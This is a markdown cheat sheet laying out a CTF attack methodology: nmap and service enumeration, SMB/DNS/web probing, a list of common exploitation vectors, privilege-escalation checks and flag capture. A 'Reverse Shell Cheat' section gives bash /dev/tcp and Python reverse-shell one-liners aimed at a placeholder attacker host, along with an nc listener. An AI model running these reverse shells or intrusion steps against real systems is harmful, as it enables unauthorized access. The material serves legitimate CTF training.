# Universal CTF Methodology
> Based on 0xdf, HackTheBox writeups, and CTFtime community patterns

---

## Phase 1: RECONNAISSANCE

```bash
# Fast all-port scan
nmap -p- --min-rate 10000 <IP>

# Detailed scan on open ports
nmap -sC -sV -p<ports> <IP>

# OS Detection
nmap -O <IP>

# UDP scan (top ports)
nmap -sU --top-ports 50 <IP>
```

**OS Fingerprinting (0xdf method):**
- TTL 64 = Linux/FreeBSD
- TTL 128 = Windows
- TTL 255 = Solaris/Network device
- SSH Banner → maps to exact Ubuntu/Debian version

---

## Phase 2: ENUMERATION

### Web (Port 80/443)
```bash
# Directory brute-force
feroxbuster -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
ffuf -u http://<IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt

# Virtual host discovery
ffuf -u http://<IP> -H "Host: FUZZ.<domain>" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <default_size>

# Technology identification
whatweb http://<IP>
```

### SMB (Port 445)
```bash
# Null session check
crackmapexec smb <IP> -u '' -p ''
# Guest access
crackmapexec smb <IP> -u 'guest' -p ''
# List shares
smbclient -L //<IP> -N
# Spider shares
crackmapexec smb <IP> -u '' -p '' -M spider_plus
# RPC enum
rpcclient -U '' -N <IP> -c 'enumdomusers'
```

### DNS (Port 53)
```bash
# Zone transfer attempt
dig axfr @<IP> <domain>
# Subdomain brute
gobuster dns -d <domain> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

---

## Phase 3: EXPLOITATION

### Common Vectors (in order of frequency from writeups):
1. **Web App Vulns** — SQLi, SSTI, LFI, SSRF, file upload
2. **Known CVEs** — searchsploit, Google "<service> <version> exploit"
3. **Credential Reuse** — Found creds → try SSH/WinRM/RDP
4. **Default Creds** — admin:admin, admin:password
5. **Brute Force** — hydra (last resort)

### Reverse Shell Cheat:
```bash
# Bash
bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1

# Python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'

# Listener
rlwrap nc -nlvp <LPORT>
```

---

## Phase 4: PRIVILEGE ESCALATION

### Linux
```bash
# Automated enumeration
./linpeas.sh

# Manual checks
sudo -l                    # Sudo permissions
find / -perm -4000 2>/dev/null  # SUID binaries
cat /etc/crontab          # Cron jobs
ls -la /opt /var/backups  # Interesting files
id                        # Group memberships
```

### Windows
```bash
# Automated enumeration
.\winPEAS.exe

# Manual checks
whoami /priv              # Privileges (SeImpersonate, SeBackup)
net user                  # Users
net localgroup administrators  # Admin group
```

---

## Phase 5: FLAG CAPTURE

```bash
# Linux
cat /home/*/user.txt
cat /root/root.txt

# Windows
type C:\Users\*\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

---

## Quick Decision Tree

```
Port 80/443 open?  → Web enumeration → SQLi/SSTI/LFI/SSRF
Port 445 open?     → SMB enum → null session → file hunting
Port 22 open?      → Need creds first (from other services)
Port 88 open?      → Kerberos → AS-REP Roast / Kerberoast
Port 3389 open?    → RDP (need creds)
Port 5985 open?    → WinRM (evil-winrm with creds)
Port 1433 open?    → MSSQL (xp_cmdshell if admin)
Port 3306 open?    → MySQL (check for file read/write)
```
